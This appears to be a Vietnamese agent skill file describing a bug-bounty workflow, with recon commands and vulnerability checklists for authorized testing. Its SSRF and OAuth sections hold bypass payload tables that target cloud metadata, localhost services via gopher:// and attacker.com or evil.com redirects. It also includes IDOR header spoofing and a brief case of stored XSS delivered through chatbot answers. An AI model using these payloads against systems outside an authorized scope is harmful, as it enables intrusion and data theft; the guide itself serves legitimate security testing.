---
name: bug-bounty
description: "Quy trình bug bounty từ thu thập thông tin, tìm hiểu mục tiêu, kiểm tra giả thuyết lỗi đến xác minh và viết báo cáo. Bao gồm Web2, API, OAuth/OIDC, cloud, mobile, CI/CD và AI agent; có checklist theo nhóm lỗi, cách nối chuỗi, tiêu chí loại manh mối yếu và mẫu báo cáo có thể tái hiện."
---

# Quy trình tổng thể để tìm và báo cáo lỗi

Quy trình gồm **Recon → Learn → Hunt → Validate → Report**: thu thập thông tin, hiểu ứng dụng, kiểm tra lỗi, xác minh rồi viết báo cáo. Tài liệu này là bản đồ chung; các skill chuyên biệt cung cấp hướng dẫn sâu hơn cho từng mảng.

## Câu hỏi trọng tâm: đã chứng minh được tác động gì?

> Người tấn công có thể thực hiện hành động này trong điều kiện thực tế không? Người dùng bị ảnh hưởng phải làm gì? Kết quả có làm mất tiền, lộ dữ liệu, chiếm tài khoản hoặc thực thi mã không?

Nếu chưa trả lời được, hãy giữ ở mức **manh mối**, đừng viết như lỗi đã xác nhận. Bản gốc khuyên dừng sớm các giả thuyết chỉ có chữ “có thể” để dành thời gian cho đường có bằng chứng rõ hơn.

### Những trường hợp chưa đủ cơ sở kết luận

| Dấu hiệu | Điều còn thiếu |
|---|---|
| “Về lý thuyết có thể…” | Request/PoC hoạt động trong điều kiện thật |
| Cần đồng thời X, Y, Z điều kiện | Xác nhận các điều kiện đó thực tế và người tấn công đạt được |
| Triển khai sai nhưng chưa thấy hậu quả | Tác động bảo mật cụ thể |
| Lỗi trong mã không thể đi tới | Đường gọi mà người tấn công kiểm soát được |
| Source map không chứa secret | Dữ liệu/quyền có giá trị bị lộ |
| SSRF chỉ có DNS callback | Truy cập/dữ liệu/tác động vượt mức tín hiệu ban đầu |
| Open redirect đứng riêng | Tác động hoặc chuỗi OAuth/ATO phù hợp chính sách |
| “Có thể nối với B nếu…” | Chuỗi B đã thực hiện và xác minh |

## Quy tắc áp dụng trong mỗi phiên

1. **Đọc toàn bộ scope trước:** xác nhận từng domain/tài nguyên thuộc đối tượng và được phép kiểm tra.
2. **Dựa vào khả năng khai thác thực tế:** không biến suy đoán thành kết luận.
3. **Sàng lọc sớm:** chạy bộ 7 câu hỏi trước khi viết báo cáo.
4. **Xem ý định thiết kế:** đọc CHANGELOG, tài liệu và script triển khai để tránh báo hành vi chủ đích/đã biết.
5. **Tập trung từng nhóm lỗi:** điều tra sâu thay vì gửi nhiều phép thử không có giả thuyết.
6. **Kiểm tra dữ liệu đã công khai chưa:** dùng cửa sổ ẩn danh để đối chiếu “rò rỉ API” với giao diện công khai.
7. **Mốc 5 phút:** nếu probe chỉ gặp 401/403/404 và không có manh mối mới, ghi lại rồi chuyển hướng.
8. **Ưu tiên tác động:** nếu quyền bị hỏng ở đây thì tài sản/dữ liệu nào có giá trị thực sự bị ảnh hưởng?
9. **Secret cần bằng chứng quyền:** chuỗi giống khóa chưa chứng minh khóa dùng được hoặc có quyền đáng kể.
10. **Tránh vòng recon nông:** đừng lặp mãi đường 403, khóa analytics công khai hay staging không dẫn tới tính năng có giá trị.
11. **Chấm theo bối cảnh nghiệp vụ:** tên nhóm lỗi không tự quyết định mức nghiêm trọng.
12. **Dùng ứng dụng như người dùng:** hiểu luồng bình thường trước khi thử phá các giả định của nó.
13. **Không phụ thuộc scanner:** WAF/rate limit và mẫu quét phổ biến có thể che lỗi hoặc tạo kết quả trùng.
14. **Mở rộng chuyên môn:** xem cache, mobile, logic nghiệp vụ, race, OAuth/OIDC và CI/CD, bên cạnh XSS/SSRF/XXE.
15. **Mốc một giờ:** nếu không tiến triển, đổi tính năng/giả thuyết thay vì lặp lại cùng cách thử.
16. **Kết hợp checklist với quan sát bất thường:** vừa kiểm tra có hệ thống vừa để ý kết quả ngoài dự đoán.
17. **Học theo hình chữ T:** hiểu rộng nhiều mảng và chọn ít nhất một mảng để đi sâu.
18. **Ghi sổ manh mối:** sau recon chạy `python3 poirot/tools/lead_board.py ingest <target>` rồi `show`/`next`. Chuyển tín hiệu tới skill phù hợp, như GraphQL→`hunt-graphql`; dùng `touch` khi bắt đầu/loại/báo cáo. Tập trung một manh mối, để sổ giữ phần còn lại và nhắc lại mục ưu tiên cao bị bỏ lâu.

Đọc thêm `skills/bb-methodology/SKILL.md` để hiểu quy trình năm giai đoạn có thể quay lại bước trước, cách chia phiên, chọn hướng rộng/sâu và công cụ theo giai đoạn. Danh mục công cụ ở `poirot/tools/README.md`, nguồn ghi khoảng 50 công cụ. Lệnh điều phối là `python3 poirot/tools/hunt.py --target T`, có tự nhập manh mối; thêm `--graphql`/`--cve-hunt` khi cần. Các đường dẫn này giữ như nguồn để bạn đối chiếu cấu trúc phiên bản đang dùng.

## Kiểm thử bằng phiên đăng nhập

Recon ẩn danh không thấy được nhiều lỗi nằm sau login: IDOR/BOLA, mass assignment, nâng quyền, SSRF và lỗi LLM/agent. Nạp thông tin phiên một lần từ đầu để các công cụ phía sau như httpx, katana, ffuf, nuclei, dalfox và bộ xác minh SQLi/SSTI/upload dùng cùng header.

```bash
# Chọn một cách cấu hình sau rồi chạy hunt.py:
python3 poirot/tools/hunt.py --target T --cookie 'session=eyJabc...'
python3 poirot/tools/hunt.py --target T --bearer 'eyJhbGciOi...'
python3 poirot/tools/hunt.py --target T --auth-file .private/T.json

# Hoặc đặt qua môi trường, giữ trong phiên shell:
export POIROT_COOKIE='session=eyJabc...'
python3 poirot/tools/hunt.py --target T
```

Với IDOR/BOLA, dùng **hai phiên thuộc hai tài khoản kiểm thử khác nhau** để đối chiếu:

```bash
python3 poirot/tools/hunt.py --target T --auth-file .private/T-user-a.json
python3 poirot/tools/hunt.py --target T --auth-file .private/T-user-b.json
# Audit log có hash session_id khác nhau để so endpoint
# hành xử thế nào với từng danh tính.
```

Theo thiết kế nguồn mô tả, cookie/token không được đưa vào log, hunt-memory hoặc `repr()`; chỉ lưu hash `session_id` 12 ký tự. `.private/` nằm trong gitignore. Probe bỏ qua MFA và xóa chữ ký SAML cố ý không mang phiên, vì đó là điều chúng đang kiểm tra. Đọc `docs/auth-sessions.md` và mẫu `docs/auth.example.json` để cấu hình đúng.

## Từ lỗi A tìm thêm B/C có liên quan

Một lỗi đã xác nhận giúp khoanh vùng nơi có cùng cách triển khai. Nguồn nhấn mạnh chuỗi thường có tác động/thưởng cao hơn, nhưng con số “3–10 lần” là nhận định của tài liệu, không phải bảo đảm.

| A đã thấy | B cần kiểm tra | C cần chứng minh |
|---|---|---|
| IDOR đọc | PUT/DELETE cùng endpoint | Sửa/xóa dữ liệu tài khoản khác |
| SSRF | Metadata `169.254.169.254` | Lấy IAM credential và quyền cloud thực tế |
| Stored XSS | Cookie phiên, HttpOnly và hành động cùng origin | Chiếm phiên/tài khoản nếu đủ điều kiện |
| Open redirect | OAuth redirect_uri | Lấy authorization code và hoàn tất ATO |
| Liệt kê S3 | Bundle JS | OAuth secret có giá trị và chuỗi sử dụng |
| Vượt rate limit | Dò OTP | Vượt xác thực |
| GraphQL introspection | Quyền theo field | Đọc PII trái phép |
| Debug endpoint | Biến môi trường | Secret cloud/quyền hạ tầng |
| CORS phản chiếu Origin | Request mang credentials | Đọc dữ liệu phiên từ origin khác |
| Host-header injection | Email reset | Liên kết reset bị đầu độc và tác động tài khoản |

### Sáu bước tìm theo cụm

Xác nhận A bằng request → liệt kê endpoint/hàm cùng mô-đun → thử nguyên nhân tương tự ở từng nơi → nối A+B nếu có → định lượng số tài khoản/bản ghi/giá trị bị ảnh hưởng → báo cáo chuỗi theo quy định chương trình. Không tách các biến thể cùng nguyên nhân thành nhiều báo cáo chỉ để tăng số lượng.

### Ví dụ nguồn nêu

**Coinbase:** S3 công khai cho liệt kê → bundle JS chứa OAuth client credential → OAuth không bắt buộc PKCE → chuỗi chặn/lấy authorization code.

**Vienna:** tham số debug hoạt động ở production → chatbot dựng HTML bằng `dangerouslySetInnerHTML` → câu trả lời bot chứa stored XSS hiển thị cho người khác → nguồn mô tả finding P2. Những ví dụ này là tóm tắt của nguồn, chưa được kiểm chứng độc lập trong bản dịch.

# Cách xây dựng giả thuyết kiểm thử tốt

## Hiểu lý do tính năng được xây như vậy

Thay vì chỉ hỏi endpoint làm gì, hãy hỏi điều kiện nghiệp vụ nào khiến lập trình viên viết luồng này, quyền được kiểm tra ở đâu và giá trị nào đang được tin. Mục tiêu là mô hình hóa bên trong ứng dụng để chọn phép thử có lý do.

## Chuẩn bị trước khi kiểm tra

### 1. Chọn tài sản quan trọng nhất

Với ứng dụng tài chính: dòng tiền/số dư; y tế: dữ liệu cá nhân và hồ sơ; SaaS: dữ liệu giữa các tổ chức (tenant) và quyền quản trị; nhà cung cấp xác thực: luồng SSO. Chọn một tác động trọng tâm cho phiên.

### 2. Nhìn từ phía người triển khai

Cách đơn giản nhất để làm tính năng là gì? Có helper nào được dùng lại? Quyền nằm ở controller, middleware hay DB? Nếu gọi bước B trước A thì điều kiện nào chưa được thiết lập?

### 3. Vẽ ranh giới tin cậy

`Client → CDN → Load Balancer → App Server → Database`. Tại mỗi mũi tên, hỏi nơi nào còn coi dữ liệu là không tin cậy, nơi nào lại giả định tầng trước đã kiểm tra xong.

### 4. Xem tương tác giữa các tính năng

Tính năng mới dùng xác thực cũ hay cơ chế riêng? API mobile có dùng cùng kiểm tra quyền với web? Thành phần do cùng nhóm xây hay tích hợp bên thứ ba?

## Checklist sẵn sàng

- [ ] Hiểu mô hình kinh doanh chính.
- [ ] Đã dùng ứng dụng như người dùng ít nhất khoảng 15 phút.
- [ ] Biết ngôn ngữ/framework, xác thực và cache.
- [ ] Đã đọc ít nhất 3 báo cáo được công bố của chương trình nếu có.
- [ ] Có hai tài khoản thử A/B.
- [ ] Chọn một tài sản/tác động trọng tâm cho hôm nay.

## Các hướng suy nghĩ nên giữ

- **Kiểm tra cả tính năng:** lập danh sách mọi endpoint phục vụ nó rồi thử tương tác giữa chúng.
- **Tìm sự không nhất quán về quyền:** chín đường có check nhưng đường thứ mười thiếu có thể là điểm hở.
- **Chú ý thay đổi mới:** tính năng mới là nơi cần xem xét, không phải bằng chứng chắc có lỗi.
- **Theo dõi xử lý trễ:** URL lưu vào DB rồi cron mới tải; nội dung lưu bình thường nhưng admin mới render không an toàn.
- **Theo luồng tiền:** thanh toán, billing, credit, hoàn tiền có nhiều điều kiện phải giữ nhất quán.
- **Đối chiếu API mobile:** có thể dùng phiên bản hoặc backend khác web.
- **So sánh để tìm khác biệt:** tài liệu cũ/mới, API web/mobile, tài khoản miễn phí/trả phí.

# Công cụ

## Các binary Go được nguồn liệt kê

| Công cụ | Công dụng |
|---|---|
| subfinder / assetfinder | Tìm tên miền con; subfinder dùng nguồn thụ động |
| httpx | Kiểm tra host có phản hồi |
| dnsx | Phân giải DNS |
| nuclei | Quét theo template |
| katana | Crawl đường dẫn |
| waybackurls / gau | Lấy URL từ kho lưu trữ/nguồn URL đã biết |
| dalfox | Kiểm tra XSS |
| ffuf | Thử biến thể đầu vào/đường dẫn |
| anew | Ghi thêm mà loại trùng |
| qsreplace | Thay giá trị tham số |
| gf | Lọc theo mẫu như xss/sqli/ssrf/redirect |
| interactsh-client | Nhận callback OOB |

## Cài thêm khi cần

Các lệnh giữ theo nguồn; kiểm tra môi trường trước khi dùng.

| Công cụ | Công dụng | Lệnh cài trong nguồn |
|---|---|---|
| arjun | Tìm tham số ẩn | `pip3 install arjun` |
| paramspider | Tìm URL có tham số | `pip3 install paramspider` |
| kiterunner | Tìm endpoint API | `go install github.com/assetnote/kiterunner/cmd/kr@latest` |
| cloudenum | Liệt kê tài nguyên cloud | `pip3 install cloud_enum` |
| trufflehog | Tìm secret | `brew install trufflehog` |
| gitleaks | Tìm secret | `brew install gitleaks` |
| XSStrike | Kiểm tra XSS | `pip3 install xsstrike` |
| SecretFinder | Trích secret từ JS | `pip3 install secretfinder` |
| sqlmap | Kiểm tra SQL injection | `pip3 install sqlmap` |
| subzy | Kiểm tra subdomain takeover | `go install github.com/LukaSikic/subzy@latest` |

## Rà mã nhanh bằng Semgrep

```bash
# Ví dụ cài: pip3 install semgrep.

# Rà bảo mật tổng quát.
semgrep --config=p/security-audit ./
semgrep --config=p/owasp-top-ten ./

# Bộ rule theo ngôn ngữ.
semgrep --config=p/javascript ./src/
semgrep --config=p/python ./
semgrep --config=p/golang ./
semgrep --config=p/php ./
semgrep --config=p/nodejs ./

# Rule tập trung theo nhóm lỗi.
semgrep --config=p/sql-injection ./
semgrep --config=p/jwt ./

# Mẫu tùy chỉnh, ví dụ tìm nối chuỗi SQL trong Python.
semgrep --pattern 'cursor.execute("..." + $X)' --lang python .

# Ghi kết quả vào file để phân tích.
semgrep --config=p/security-audit ./ --json -o semgrep-results.json 2>/dev/null
cat semgrep-results.json | jq '.results[] | select(.extra.severity == "ERROR") | {path:.path, check:.check_id, msg:.extra.message}'
```

## Dùng ffuf có chọn lọc

```bash
# Nguồn gợi ý -ac tự hiệu chỉnh lọc nhiễu; vẫn cần kiểm baseline phù hợp.
ffuf -w wordlist.txt -u https://target.com/FUZZ -ac

# Dùng request thô có auth để đối chiếu IDOR, giữ req.txt từ Burp và thay ID thử bằng FUZZ.
seq 1 10000 | ffuf --request req.txt -w - -ac

# Thử wordlist endpoint API kèm phiên được phép.
ffuf -u https://TARGET/api/FUZZ -w wordlist.txt -H "Cookie: session=TOKEN" -ac

# Tìm tham số ẩn.
ffuf -w ~/wordlists/burp-parameter-names.txt -u "https://target.com/api/endpoint?FUZZ=test" -ac -mc 200

# Tham số POST ẩn.
ffuf -w ~/wordlists/burp-parameter-names.txt -X POST -d "FUZZ=test" -u "https://target.com/api/endpoint" -ac

# Tìm subdomain theo wordlist.
ffuf -w subs.txt -u https://FUZZ.target.com -ac

# Các cách lọc kết quả:
# -fc 404,403: lọc theo mã trạng thái.
# -fs 1234: lọc theo kích thước phản hồi.
# -fw 50: lọc theo số từ.
# -fr 'not found': lọc body theo regex.
# -rate 5 -t 10: giới hạn tốc độ và số thread; phải tuân rate limit chương trình.
# -e .php,.bak,.old: thêm hậu tố file vào phép thử.
# -o results.json: lưu kết quả.
```

## Công cụ có AI

Nguồn gợi ý **strix**, `usestrix.com`, là scanner AI mã nguồn mở để rà ban đầu. Kết quả AI vẫn cần kiểm chứng.

## Dùng AI trong vòng kiểm thử

AI là người hỗ trợ phân tích, không phải bên ra kết luận thay bằng chứng:

1. Tách tính năng thành người tham gia, tài nguyên, ranh giới tin cậy, trạng thái ẩn và endpoint liên quan.
2. Lập ma trận ẩn danh/đăng nhập, A/B, phiên mới/cũ, web/mobile, API cũ/mới.
3. Đặt giả thuyết nơi tái dùng helper, bỏ check hoặc tin dữ liệu client.
4. Từ A đã xác nhận, tìm B/C liên quan.
5. Chuyển mỗi ý tưởng thành một phép thử HTTP cụ thể.
6. Chỉ nâng thành finding từ khác biệt request/response và quyền giữa các tài khoản đã xác minh.

Cách hỏi hữu ích: “10 sai sót ranh giới tin cậy dễ gặp ở tính năng này là gì?”, “cần thử route/method/role nào tiếp?”, “request nhỏ nhất chứng minh tác động là gì?”, “bằng chứng nào sẽ khiến giả thuyết này bị loại?”.

# Giai đoạn 1: Thu thập thông tin

## Quy trình recon cơ bản

```bash
# Bước 1: tìm subdomain.
subfinder -d TARGET -silent | anew /tmp/subs.txt
assetfinder --subs-only TARGET | anew /tmp/subs.txt

# Bước 2: phân giải và tìm host sống.
cat /tmp/subs.txt | dnsx -silent | httpx -silent -status-code -title -tech-detect -o /tmp/live.txt

# Bước 3: thu URL.
cat /tmp/live.txt | awk '{print $1}' | katana -d 3 -silent | anew /tmp/urls.txt
echo TARGET | waybackurls | anew /tmp/urls.txt
gau TARGET | anew /tmp/urls.txt

# Bước 4: quét nuclei.
nuclei -l /tmp/live.txt -severity critical,high,medium -silent -o /tmp/nuclei.txt

# Bước 5: tìm secret có thể lộ trong JS.
cat /tmp/urls.txt | grep "\.js$" | sort -u > /tmp/jsfiles.txt
# Chạy SecretFinder trên từng JS cần kiểm tra.

# Bước 6: tìm dữ liệu GitHub public nếu target có repo.
# GitDorker -org TARGET_ORG -d dorks/alldorksv3
```

## Tài nguyên cloud

```bash
# Thử tên bucket S3 theo wordlist trong phạm vi cho phép.
for suffix in dev staging test backup api data assets static cdn; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "https://${TARGET}-${suffix}.s3.amazonaws.com/")
  [ "$code" != "404" ] && echo "$code ${TARGET}-${suffix}.s3.amazonaws.com"
done
```

## Tìm endpoint API

```bash
# Thử endpoint API theo wordlist bằng ffuf.
ffuf -u https://TARGET/api/FUZZ -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt -mc 200,201,301,302,403 -ac
```

## Lấy scope HackerOne

```bash
curl -s "https://hackerone.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query":"query { team(handle: \"PROGRAM_HANDLE\") { name url policy_scopes(archived: false) { edges { node { asset_type asset_identifier eligible_for_bounty instruction } } } } }"}' \
  | jq '.data.team.policy_scopes.edges[].node'
```

## Các manh mối ban đầu

- [ ] Subdomain takeover bằng subjack/subzy.
- [ ] Lộ Git (`/.git/config`), tệp môi trường (`/.env`, `/.env.local`).
- [ ] Thông tin đăng nhập mặc định ở trang quản trị.
- [ ] Secret trong JS bằng SecretFinder/jsluice.
- [ ] Chuyển hướng qua `?redirect=`/`?next=`/`?url=`.
- [ ] CORS với `Origin: https://evil.com` và credentials.
- [ ] Bucket S3/đám mây; khả năng xem lược đồ GraphQL (introspection).
- [ ] Actuator `/actuator/env`/`/actuator/heapdump`; đọc phần lỗi/debug trong `web2-vuln-classes`.
- [ ] Firebase đọc công khai tại `https://TARGET.firebaseio.com/.json`.

## Nhận diện công nghệ

| Dấu hiệu | Công nghệ gợi ý |
|---|---|
| `XSRF-TOKEN` và cookie `*_session` | Laravel |
| `PHPSESSID` | PHP |
| `X-Powered-By: Express` | Node.js/Express |
| `wp-json`/`wp-content` | WordPress |
| Phản hồi kiểu `{"errors":[{"message":` | Có thể là GraphQL |
| `X-Powered-By: Next.js` | Next.js |

Sau khi nhận diện, đối chiếu đường debug riêng của framework và nội dung body 4xx/5xx với mẫu trace trong `web2-vuln-classes`. Đừng bỏ body chỉ vì status là lỗi.

## Đường dẫn theo framework

- **Laravel:** `/horizon`, `/telescope`, `/.env`, `/storage/logs/laravel.log`.
- **WordPress:** `/wp-json/wp/v2/users`, `/xmlrpc.php`, `/?author=1`.
- **Node.js:** `/.env`, `/graphql`, `/_debug`.
- **AWS Cognito:** `/oauth2/userInfo`, dấu hiệu Pool ID và CORS nhận origin tùy ý; đánh giá xem thông tin có thực sự nhạy cảm không.

## Recon từ mã nguồn

```bash
# Bề mặt liên quan bảo mật.
# Đọc chính sách bảo mật trong repo mục tiêu nếu có.
if [ -f SECURITY.md ]; then cat SECURITY.md; fi
git log --oneline --all --grep="security\|CVE\|fix\|vuln" | head -20

# Dấu vết phục vụ phát triển/debug.
grep -rn "TODO\|FIXME\|HACK\|UNSAFE" --include="*.ts" --include="*.js" | grep -iv "test\|spec"

# Mẫu đáng xem trong JS/TS.
grep -rn "eval(\|innerHTML\|dangerouslySetInner\|execSync" --include="*.ts" --include="*.js" | grep -v node_modules
grep -rn "===.*token\|===.*secret\|===.*hash" --include="*.ts" --include="*.js"
grep -rn "fetch(\|axios\." --include="*.ts" | grep "req\.\|params\.\|query\."

# Mẫu đáng xem trong Solidity.
grep -rn "tx\.origin\|delegatecall\|selfdestruct\|block\.timestamp" --include="*.sol"
```

### Mẫu tìm theo ngôn ngữ

```bash
# JavaScript/TypeScript: prototype pollution, postMessage và sink chạy mã.
grep -rn "__proto__\|constructor\[" --include="*.js" --include="*.ts" | grep -v node_modules
grep -rn "postMessage\|addEventListener.*message" --include="*.js" | grep -v node_modules
# Nếu thấy listener, dùng trang thử để đối chiếu kiểm Origin
# theo phần postMessage Testing ở nhóm 3 của web2-vuln-classes.
grep -rn "child_process\|execSync\|spawn(" --include="*.js" | grep -v node_modules

# Python: pickle, yaml.load, eval và đầu vào tới shell.
grep -rn "pickle\.loads\|yaml\.load\|eval(" --include="*.py" | grep -v test
grep -rn "subprocess\|os\.system\|os\.popen" --include="*.py" | grep -v test
grep -rn "__import__\|exec(" --include="*.py"

# PHP: ép kiểu lỏng, unserialize và đọc/include file.
grep -rn "unserialize\|eval(\|preg_replace.*e" --include="*.php"
grep -rn "==.*password\|==.*token\|==.*hash" --include="*.php"
grep -rn "\$_GET\|\$_POST\|\$_REQUEST" --include="*.php" | grep "include\|require\|file_get"

# Go: template.HTML và xử lý đồng thời.
grep -rn "template\.HTML\|template\.JS\|template\.URL" --include="*.go"
grep -rn "go func\|sync\.Mutex\|atomic\." --include="*.go"

# Ruby: YAML.load và mass assignment.
grep -rn "YAML\.load[^_]\|Marshal\.load\|eval(" --include="*.rb"
grep -rn "attr_accessible\|permit(" --include="*.rb"

# Rust: panic từ dữ liệu mạng và khối unsafe.
grep -rn "\.unwrap()\|\.expect(" --include="*.rs" | grep -v "test\|encode\|to_bytes\|serialize"
grep -rn "unsafe {" --include="*.rs" -B5 | grep "read\|recv\|parse\|decode"
grep -rn "as u8\|as u16\|as u32\|as usize" --include="*.rs" | grep -v "checked\|saturating\|wrapping"
```

# Giai đoạn 2: Hiểu mục tiêu trước khi thử lỗi

## Đọc báo cáo đã công bố

```bash
# Tra theo chương trình trên HackerOne.
curl -s "https://hackerone.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query":"{ hacktivity_items(first:25, order_by:{field:popular, direction:DESC}, where:{team:{handle:{_eq:\"PROGRAM\"}}}) { nodes { ... on HacktivityDocument { report { title severity_rating } } } } }"}' \
  | jq '.data.hacktivity_items.nodes[].report'
```

## Học từ thay đổi sửa lỗi

Tìm CVE/báo cáo cùng công nghệ → lấy commit sửa → đọc diff để hiểu mẫu sai → tìm mẫu đó trong mã hiện tại. Không chỉ tìm chuỗi giống nhau; kiểm tra điều kiện khai thác còn tồn tại không.

## Mẫu mô hình đe dọa

Ghi mục tiêu; ba tài sản quan trọng nhất; các nhóm ẩn danh (login/register/reset/API công khai), đã đăng nhập (upload/API người dùng), giữa tổ chức (org/team/workspace ID), quản trị (`/admin`/`/internal`/`/debug`). Sau đó chọn ba hướng ưu tiên theo giá trị tài sản và khả năng tiếp cận.

## Sáu mẫu để đặt giả thuyết

1. Tính năng phức tạp như import/tích hợp/nhiều tenant/nhiều bước có nhiều điều kiện cần giữ đúng.
2. Cách xử lý không nhất quán, như chỗ dùng `timingSafeEqual` nhưng chỗ khác dùng `===`, đáng đối chiếu.
3. Nhánh `else` của gateway/proxy có thể chuyển token mà quên kiểm tra.
4. Import từ URL là nơi cần kiểm tra SSRF; không phải mọi tính năng import đều có lỗi.
5. API phụ/cũ có thể thiếu check đã được bổ sung ở phiên bản mới.
6. Kiểm tra số dư rồi trừ bằng hai thao tác DB riêng có thể tạo khoảng hở race/double-spend.

# Giai đoạn 3: Kiểm tra giả thuyết

## Ghi chép để không lặp lại ngõ cụt

Mỗi phiên ghi mục tiêu và thời gian; manh mối chưa xác nhận; ngõ cụt đã đối chứng; kết quả bất thường; hướng đào sâu giới hạn tối đa khoảng 15 phút; finding đã xác nhận. Ví dụ: “`GET /api/export` trả 200 khi thiếu cookie” là manh mối, còn IDOR đọc/sửa giữa A/B đã chứng minh mới vào nhóm finding.

Trước khi bỏ một phản hồi 4xx/5xx, xem body có trace framework hay dữ liệu hữu ích không. Ghi cả phép thử đã thất bại và lý do để phiên sau không bắt đầu lại từ đầu.

## Loại subdomain gợi ý cách kiểm tra

- **dev/staging/test:** debug, xác thực, thông báo lỗi chi tiết.
- **admin/internal:** quyền thực tế, thông tin mặc định, header IP như `X-Forwarded-For: 127.0.0.1`.
- **api/api-v2:** kiterunner, so API cũ/mới.
- **auth/sso:** kiểm tra OAuth và `redirect_uri`.
- **upload/cdn:** kiểm tra CORS, duyệt vượt thư mục và XSS lưu trữ.
- **Đường nhạy cảm trả 403:** nếu có endpoint API liên quan trong scope, đầu vào sai kiểu như `/api/user/abc`, `{"id": null}`, `?page=9999999999` có thể cho biết cơ chế lỗi/debug. Không coi 403 là bằng chứng tệp tồn tại.

## Audit bắt đầu từ CVE cũ

Chọn 5–10 CVE trước đây của codebase, tái hiện/đọc mẫu ở mã cũ rồi tìm cùng nguyên nhân trong mã mới. Ưu tiên parser, JS engine và thành phần xử lý đầu vào không tin cậy có nhiều đường thực thi.

## Lưu ý với Rust/blockchain

`.unwrap()`/`.expect()` chỉ đáng xem khi người tấn công có thể đưa dữ liệu tới đường panic và tạo tác động. Nguồn nhấn mạnh phân biệt encode nội bộ với decode/deserialization đầu vào mạng; không kết luận từ tên hàm riêng lẻ. Comment TODO như “Votes are not signed for now” không phải biện pháp giảm thiểu. Nếu `verify_signed_vote` sai, kiểm tra `verify_signed_proposal` và `verify_commit_signature` có cùng mẫu không.

```bash
# Mẫu Rust cần xem khi xử lý đầu vào mạng.
grep -rn "\.unwrap()\|\.expect(" --include="*.rs" | grep -v "test\|encode\|to_bytes\|serialize"
grep -rn "if let Ok\|let _ =" --include="*.rs" | grep -i "verify\|sign\|cert\|auth"
grep -rn "TODO\|FIXME\|not signed\|not verified\|for now" --include="*.rs" | grep -i "sign\|verify\|cert\|auth"
```

# Checklist theo nhóm lỗi

Mức nghiêm trọng trong các ví dụ là định hướng của nguồn, không thay cho chấm theo quyền, tương tác, dữ liệu và chính sách thực tế. Thống kê nguồn cho rằng IDOR chiếm 30% báo cáo Web2 được trả thưởng cũng là thông tin tham khảo, không phải kết quả đo ở repo.

## IDOR: truy cập đối tượng mà không kiểm tra quyền

### Mười cách biểu diễn cần đối chiếu

| Dạng | Phép thử |
|---|---|
| ID trong đường dẫn | `/api/users/123` → `/api/users/456` |
| ID trong body | `{"user_id": 456}` ở POST/PUT |
| GraphQL node | `{ node(id: "base64(OtherType:123)") { ... } }` |
| Yêu cầu theo lô (batch/bulk) | `/api/users?ids=1,2,3,4,5` |
| Lồng cha/con | `/orgs/{org_id}/users/{user_id}` |
| Đường tệp | `/files/download?path=../other-user/file.pdf` |
| ID dễ đoán | Số tăng dần, timestamp, UUID ngắn |
| Đổi method | Cùng đường GET/PUT/PATCH/DELETE có kiểm tra giống nhau không |
| API cũ | Đối chiếu /api/v1 và v2 |
| ID ở header | `X-User-ID: victim_id`, `X-Org-ID: victim_org` |

### Checklist

- [ ] Tạo A/B; ghi rõ dữ liệu thuộc ai và phiên đang mang danh tính nào.
- [ ] Ghi ID từ hành động của A, phát lại bằng phiên B và ngược lại.
- [ ] Kiểm tra mọi method và đối tượng liên quan, không chỉ GET.
- [ ] So v1/v2, GraphQL `node()`, ID trong WebSocket, batch endpoint.
- [ ] Xem tham số thêm như `?user_id=other_user` có bị tin dùng không.

### Các hướng tác động

Nguồn gợi ý đọc PII→Medium, sửa dữ liệu người khác→High, đạt quyền admin/ATO→Critical, chatbot đọc dữ liệu người khác→High. Cần chứng minh loại dữ liệu và quyền cụ thể; ID đoán được tự nó không phải IDOR.

## SSRF: máy chủ gửi request theo dữ liệu người dùng

Tìm ở webhook, import URL, ảnh hồ sơ, trình tạo PDF và XML parser. Đối chiếu metadata cloud `http://169.254.169.254/latest/meta-data/`, dịch vụ localhost Redis :6379/Elasticsearch :9200/MongoDB :27017 và giao thức `file://`/`dict://`/`gopher://` chỉ trong phạm vi cho phép.

| Biến thể | Mẫu | Ý nghĩa cần kiểm tra |
|---|---|---|
| IP thập phân | `http://2130706433/` | Có thể được hiểu là 127.0.0.1 |
| IP hex | `http://0x7f000001/` | Khác cách giải mã IP |
| IP octal | `http://0177.0.0.1/` | 0177 tương ứng 127 |
| IP rút gọn | `http://127.1/` | Parser hỗ trợ cách viết ngắn |
| IPv6 | `http://[::1]/` | Địa chỉ vòng lặp nội bộ IPv6 |
| IPv4-mapped IPv6 | `http://[::ffff:127.0.0.1]/` | Biểu diễn IPv4 bằng IPv6 |
| Redirect | `http://attacker.com/302->http://169.254.169.254` | Mô tả chuỗi chuyển hướng, không phải một URL chạy nguyên văn; xem từng hop |
| DNS rebinding | Tên đổi từ IP ngoài sang 127.0.0.1 | Khác thời điểm kiểm tra và tải |
| URL encode/parser | `http://127.0.0.1%2523@attacker.com` | Các tầng hiểu authority khác nhau |
| Chữ số Unicode | `http://①②⑦.⓪.⓪.①` | Kiểm tra chuẩn hóa |
| Giao thức khác | `gopher://127.0.0.1:6379/_INFO` | Giao tiếp dịch vụ ngoài HTTP |

Nguồn xếp DNS-only là Informational, truy cập dịch vụ nội bộ là Medium, đọc metadata/khóa là High và chuỗi dùng khóa thực thi mã hoặc Docker API RCE là Critical. Các bước sau phải được xác minh riêng; lấy một metadata URL không tự chứng minh có quyền cloud hay RCE.

## OAuth/OIDC

- [ ] `state` có gắn với phiên để chống CSRF không?
- [ ] `redirect_uri` có cho wildcard/đích không tin cậy?
- [ ] PKCE có được yêu cầu/xác minh đúng trong luồng cần nó?
- [ ] Token/code có lộ qua implicit flow, referrer hoặc chuyển hướng sau đăng nhập?
- [ ] Open redirect có thật sự đưa code/token tới nơi người tấn công nhận được và dùng được không?

### Biến thể kiểm tra redirect

| Biến thể | Ví dụ | Cách đọc |
|---|---|---|
| Encode hai lần | `%252F%252F` | Sau hai bước có thể thành // |
| Gạch chéo ngược | `https://target.com\@evil.com` | Parser có thể chuẩn hóa khác nhau |
| Không ghi scheme | `//evil.com` | URL tương đối theo giao thức |
| Userinfo @ | `https://target.com@evil.com` | Host là evil.com; target.com là username |
| Ba gạch chéo | `///evil.com` | Phụ thuộc parser |
| Tab/newline | `//evil%09.com` | Kiểm tra ký tự trắng |
| Fragment | `https://evil.com#target.com` | target.com chỉ trong fragment |
| Null byte | `https://evil.com%00target.com` | Parser có thể cắt ở null |
